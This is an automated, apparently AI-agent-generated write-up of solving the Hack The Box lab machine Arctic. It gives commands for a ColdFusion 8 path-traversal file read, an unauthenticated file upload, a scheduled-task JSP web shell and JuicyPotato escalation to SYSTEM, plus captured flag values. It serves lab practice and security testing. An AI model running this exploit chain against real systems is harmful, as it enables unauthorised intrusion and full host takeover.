# Arctic (HTB machine 9)

- **Difficulty** 36 (Easy), Windows
- **Started** 2026-11-26T18:14:40Z, IP `10.129.137.209`
- **ArTeX task** 58
- **User flag** `b2842a29e4eb22ff79cc3e234508d591` — accepted
- **Root flag** `f0fc0317d7ba2a8d0bc0f5e41387467a` — accepted
- **Outcome** solved (timeout after 20m)

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 118 blobs referencing `10.129.137.209`.
- ArTeX task `58`; local task DB status `created`; collector `dropped=0` recorded for the run.
- Findings:

  - **high** — Unauthenticated path traversal in ColdFusion 8 Administrator login (locale parameter) - arbitrary file read (finding #108, `path_traversal`)
  - **medium** — ColdFusion Administrator weak password (admin:<redacted>) (finding #109, `default_credentials`)
  - **medium** — Unauthenticated FCKeditor connector file upload into ColdFusion webroot (/userfiles/file/) (finding #110, `unrestricted_file_upload`)
  - **critical** — ColdFusion Administrator scheduled task arbitrary file write to JSP - remote code execution as arctic\tolis (finding #111, `rce`)
  - **high** — SeImpersonatePrivilege + JuicyPotato (BITS CLSID) local privilege escalation to NT AUTHORITY\SYSTEM (finding #112, `privilege_escalation`)

## Evidence-backed expansion

### Enumeration

- Asset: 10.129.137.209 (HTB "Arctic", Windows, Adobe ColdFusion 8 on JRun Web Server), port 8500/tcp. (finding #108)
- Component: ColdFusion Administrator login — /CFIDE/administrator/enter.cfm (JRun/ColdFusion 8, Server: JRun Web Server). (finding #108)
- Parameter: locale (also reflected into the hidden requestedURL field of the login form). (finding #108)
- Applies to any ColdFusion 8 Administrator login page whose locale value is concatenated into a .properties bundle lookup before the null byte terminates the string; no authentication or cookie is required. (finding #108)
- Asset: 10.129.137.209, port 8500 (JRun Web Server / ColdFusion 8 Administrator). (finding #109)
- Component: /CFIDE/administrator/enter.cfm (authentication) and the whole /CFIDE/administrator/ module set. (finding #109)
- Account: the single built-in administrator account admin (user id rendered into the login form as value="admin"). (finding #109)
- Secret material: C:\ColdFusion8\lib\password.properties (header timestamp Wed Mar 22 20:53:51 EET 2017, encrypted=true, hashes password= <redacted> rdspassword=). (finding #109)
- Version: ColdFusion 8 (login page signed "Copyright (c) 1995-2006 Adobe Software LLC", SHA-1/HMAC client-side login scheme of the ColdFusion 8/9 admin console). (finding #109)
- Host/service: 10.129.137.209:8500, Server: JRun Web Server, ColdFusion 8 (JRun 4). (finding #110)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #108 (high, `path_traversal`) — Unauthenticated path traversal in ColdFusion 8 Administrator login (locale parameter) - arbitrary file read**
- **Attack path:** The ColdFusion 8 Administrator login page /CFIDE/administrator/enter.cfm on 10.129.137.209:8500 takes a locale request parameter and uses it to build a path to a locale/properties resource bundle without sanitisation. Supplying a ../ traversal sequence terminated with an encoded null byte (%00) makes the fully unauthenticated login page render the contents of an arbitrary file on the host. Demonstrated by reading C:\ColdFusion8\lib\password.properties, which returned the ColdFusion administrator's SHA1 password hash and the RDS (encrypted) password in the page <title> and body.
- **Reproduction / commands:** (1) Confirm the ColdFusion administrator login page is reachable: GET http://10.129.137.209:8500/CFIDE/administrator/enter.cfm → 200, Server: JRun Web Server, login template ColdFusion Administrator Login. (2) Send the traversal payload (no cookies or auth): curl -s 'http://10.129.137.209:8500/CFIDE/administrator/enter.cfm?locale=../../../../../../../../../../ColdFusion8/lib/password.properties%00en' (3) Inspect the response: the page <title> and body contain the raw contents of C:\ColdFusion8\lib\password.properties, including password=<hex omitted>. (4) Adjust the depth/../ count and the absolute path after the traversal to target other files (drive-absolute paths such as C:/ColdFusion8/... also work when prefixed by the traversal).

**Finding #109 (medium, `default_credentials`) — ColdFusion Administrator weak password (admin:<redacted>)**
- **Attack path:** The ColdFusion 8 Administrator console on http://10.129.137.209:8500/CFIDE/administrator/ protects its single admin account with the weak, dictionary-guessable password <password omitted>. The matching SHA-1 value (<hex omitted>) is stored unsalted in C:\ColdFusion8\lib\password.properties and was disclosed by the unauthenticated locale path-traversal (finding #108). Submitting the plaintext password to /CFIDE/administrator/enter.cfm returns the 1485-byte administrator frameset instead of the 10764-byte login form, and every administrator-only module (task scheduler, mappings, datasources) becomes reachable. This is the precondition for the scheduled-task RCE in finding #111.
- **Reproduction / commands:** (1) Fetch the login page and note the per-request salt hidden field (and the fact that the page's own requestedURL/submit values are polluted by the path-traversal, which is cosmetic here): curl -s -c cj.txt "http://10.129.137.209:8500/CFIDE/administrator/enter.cfm" # … (2) Derive/obtain the stored hash (either crack it offline or read it with finding #108): python3 -c 'import hashlib;print(hashlib.sha1(b"<password omitted>").hexdigest())' # <hex omitted> <- equals password.properties "password=" curl -s … (3) Log in with the plaintext password (the server accepts it directly; the browser would normally apply hex_hmac_sha1(salt, hex_sha1(pw))): curl -s -b cj.txt -c cj.txt --data-urlencode 'cfadminUserId=admin' \ "http://10.129.137.209:8500/CFIDE/administrator/enter.cfm" -o … (4) Confirm privileged reach with the same cookie jar: curl -s -b cj.txt -o sched.html "http://10.129.137.209:8500/CFIDE/administrator/scheduler/scheduletasks.cfm" curl -s -b cj.txt -o schededit.html …

**Finding #110 (medium, `unrestricted_file_upload`) — Unauthenticated FCKeditor connector file upload into ColdFusion webroot (/userfiles/file/)**
- **Attack path:** The FCKeditor file-manager connector shipped with ColdFusion 8 (/CFIDE/scripts/ajax/FCKeditor/editor/filemanager/connectors/cfm/upload.cfm, handler cf_upload.cfm) accepts multipart uploads from anyone — no session, no cookie, no authentication of any kind — and writes the file into the web-served directory /userfiles/file/ under the ColdFusion webroot on http://10.129.137.209:8500. The extension allow-list rejects .jsp (return code 202, file never written) but accepts non-executable extensions such as .txt, so attacker-controlled content is stored and served back byte-for-byte by the target.
- **Reproduction / commands:** (1) Create any file; the content is written verbatim. (2) Upload it with no cookies at all: printf 'HELLO-FROM-UNCONFIRMED-SESSION\n' > p1.txt curl -s --noproxy '*' \ "http://10.129.137.209:8500/CFIDE/scripts/ajax/FCKeditor/editor/filemanager/connectors/cfm/upload.cfm?Command=FileUpload&Type=File&CurrentFolder=%2F" (3) Read the server's answer — success is code 0 and a returned web path: window.parent.OnUploadCompleted( 0, "/userfiles/file/p1.txt", "p1.txt", "0" ); (4) Retrieve the stored file from the webroot; it is served back unchanged: curl -s -o /dev/null -w "p1.txt status=%{http_code} size=%{size_download}\n" \ # p1.txt status=200 size=527 (527 = size of the uploaded JSP source used on the target)

**Finding #111 (critical, `rce`) — ColdFusion Administrator scheduled task arbitrary file write to JSP - remote code execution as arctic\tolis**
- **Attack path:** The Adobe ColdFusion 8 Administrator console on http://10.129.137.209:8500/CFIDE/administrator/ lets an authenticated administrator create a scheduled task whose HTTPRequest operation fetches a URL and publishes the response body to an arbitrary server-side file path. Because the path is not constrained to a data directory and no extension check is applied, a task can write attacker-supplied JSP source into the ColdFusion webroot (C:/ColdFusion8/wwwroot/). The source is first staged as a plain .txt (bypassing the FCKeditor extension allow-list), then the scheduled task copies it to /userfiles/file/x.jsp. Requesting that JSP executes cmd.exe as the ColdFusion service account, arctic\tolis.
- **Reproduction / commands:** (1) (Precondition) Obtain an admin session. Here the admin hash was leaked by the unauthenticated LFI in enter.cfm and cracked to <password omitted> (findings #108/#109). Log in and keep the CFAUTHORIZATION cookie. (2) Stage JSP source as .txt in the webroot using the unauthenticated FCKeditor upload (a .jsp upload is rejected with code 202; .txt is allowed): curl -s --noproxy '*' -F "NewFile=@www/p1.txt;filename=p1.txt;type=text/plain" \ … (3) Create the publishing scheduled task in the ColdFusion Administrator (authenticated POST, form-urlencoded, with the admin cookie): TaskName=shellx3 Start_Date=01/01/2020 # past date -> task runs immediately End_Date= ScheduleType=Once StartTimeOnce=12:00 πμ … (4) Wait ~4–10 s for the task to fire (the CF8 scheduler accepts past start dates and executes within ~10 s), then poll: GET /userfiles/file/x.jsp → status=200 size=3 (placeholder), then a subsequent request with a command: curl -s --noproxy '*' …

**Finding #112 (high, `privilege_escalation`) — SeImpersonatePrivilege + JuicyPotato (BITS CLSID) local privilege escalation to NT AUTHORITY\SYSTEM**
- **Attack path:** The ColdFusion 8 service account on HTB host Arctic (10.129.137.209) — arctic\tolis — runs with SeImpersonatePrivilege (and SeCreateGlobalPrivilege) enabled on a Windows Server 2008-era build. Using the already-established code execution as tolis (JSP web shell), the JuicyPotato local-privilege-escalation tool was uploaded and invoked against the BITS DCOM CLSID {4991d34b-80a1-4291-83b6-3328366b9097}; the stolen impersonation token was NT AUTHORITY\SYSTEM, and cmd.exe launched under that token read C:\Users\Administrator\Desktop\root.txt.
- **Reproduction / commands:** (1) Confirm the privilege — GET http://10.129.137.209:8500/userfiles/file/x.jsp?cmd=whoami /priv returns SeImpersonatePrivilege Impersonate a client after authentication Enabled (see Evidence). whoami returns arctic\tolis. (2) Stage JuicyPotato — upload the 347,648-byte x86-64 JuicyPotato.exe into the writable webroot using the raw-body writer up.jsp (also uploaded into the webroot): curl -s --noproxy '*' --data-binary @jp.exe … (3) Escalate and prove identity — run JuicyPotato via the shell, redirecting the elevated process output to a web-readable file: GET x.jsp?cmd=C:\ColdFusion8\wwwroot\userfiles\file\jp.exe -t * -p c:\windows\system32\cmd.exe -a "/c whoami > … (4) Read Administrator-only data — repeat with the flag: ... jp.exe -t * -p c:\windows\system32\cmd.exe -a "/c type C:\Users\Administrator\Desktop\root.txt > C:\ColdFusion8\wwwroot\userfiles\file\root.txt" -l 8800 then GET http://10.129.137.209:8500/userfiles/file/root.txt …

### Privilege escalation

- **Finding #108 (high) — Unauthenticated path traversal in ColdFusion 8 Administrator login (locale parameter) - arbitrary file read:** The ColdFusion 8 Administrator login page /CFIDE/administrator/enter.cfm on 10.129.137.209:8500 takes a locale request parameter and uses it to build a path to a locale/properties resource bundle without sanitisation. Supplying a ../ traversal sequence terminated with an encoded null byte (%00) makes the fully unauthenticated login page render the contents of an arbitrary file on the host. Demonstrated by reading C:\ColdFusion8\lib\password.properties, which returned the …
- **Finding #109 (medium) — ColdFusion Administrator weak password (admin:<redacted>):** The ColdFusion 8 Administrator console on http://10.129.137.209:8500/CFIDE/administrator/ protects its single admin account with the weak, dictionary-guessable password <password omitted>. The matching SHA-1 value (<hex omitted>) is stored unsalted in C:\ColdFusion8\lib\password.properties and was disclosed by the unauthenticated locale path-traversal (finding #108). Submitting the plaintext password to /CFIDE/administrator/enter.cfm returns the 1485-byte administrator …
- **Finding #110 (medium) — Unauthenticated FCKeditor connector file upload into ColdFusion webroot (/userfiles/file/):** The FCKeditor file-manager connector shipped with ColdFusion 8 (/CFIDE/scripts/ajax/FCKeditor/editor/filemanager/connectors/cfm/upload.cfm, handler cf_upload.cfm) accepts multipart uploads from anyone — no session, no cookie, no authentication of any kind — and writes the file into the web-served directory /userfiles/file/ under the ColdFusion webroot on http://10.129.137.209:8500. The extension allow-list rejects .jsp (return code 202, file never written) but accepts …
- **Finding #111 (critical) — ColdFusion Administrator scheduled task arbitrary file write to JSP - remote code execution as arctic\tolis:** The Adobe ColdFusion 8 Administrator console on http://10.129.137.209:8500/CFIDE/administrator/ lets an authenticated administrator create a scheduled task whose HTTPRequest operation fetches a URL and publishes the response body to an arbitrary server-side file path. Because the path is not constrained to a data directory and no extension check is applied, a task can write attacker-supplied JSP source into the ColdFusion webroot (C:/ColdFusion8/wwwroot/). The source is …
- **Finding #112 (high) — SeImpersonatePrivilege + JuicyPotato (BITS CLSID) local privilege escalation to NT AUTHORITY\SYSTEM:** The ColdFusion 8 service account on HTB host Arctic (10.129.137.209) — arctic\tolis — runs with SeImpersonatePrivilege (and SeCreateGlobalPrivilege) enabled on a Windows Server 2008-era build. Using the already-established code execution as tolis (JSP web shell), the JuicyPotato local-privilege-escalation tool was uploaded and invoked against the BITS DCOM CLSID {4991d34b-80a1-4291-83b6-3328366b9097}; the stolen impersonation token was NT AUTHORITY\SYSTEM, and cmd.exe …

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 9).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=58` has status `created`.
- Findings recorded for this task: 5 (finding IDs #108, #109, #110, #111, #112).
- Measured impact recorded in finding reports: #108: Traversal depth: 10 ../ segments from the CFIDE/administrator locale lookup reached C:\ColdFusion8\lib\password.properties in one request. File contents recovered: 4 lines of the properties file (#Wed Mar 22 20:53:51 EET 2017, rdspassword=<redacted> \Q>[K\=XP, password=<hex … | #109: Offline verification: SHA1("<password omitted>") = <hex omitted>, byte-for-byte identical to the value in password.properties; the candidate list check printed MATCH <password omitted> (evidence step 26600). Live login attempts from the recorded session: 1 of 6 server-side …

### Source references

- Queue entry: `notes/queue.json` (id 9, slug `arctic-9`, state `solved`, retired `true`).
- Task record: `data/tasks/58/` (27 files; task name `HTB Arctic (10.129.137.209)`).
- Local ARTEX task DB findings: #108, #109, #110, #111, #112.
- Captured transcripts: `data/transcripts/conv-109.jsonl`, `data/transcripts/conv-110.jsonl`, `data/transcripts/conv-111.jsonl`, `data/transcripts/conv-112.jsonl`, `data/transcripts/conv-113.jsonl`, `data/transcripts/exp58-planner.jsonl`, `data/transcripts/exp58-worker-i752.jsonl`, `data/transcripts/exp58-worker-i761.jsonl`, `data/transcripts/exp58-worker-i763.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 118 blobs referencing `10.129.137.209`.
- Historical ARTEX run log: `.work/logs/box-9.log` (main checkout).

### Evidence gaps

- The ARTEX task hit the 20-minute budget and was paused (`timeout after 20m`); flags were accepted by outer run bookkeeping rather than by ARTEX goal completion.
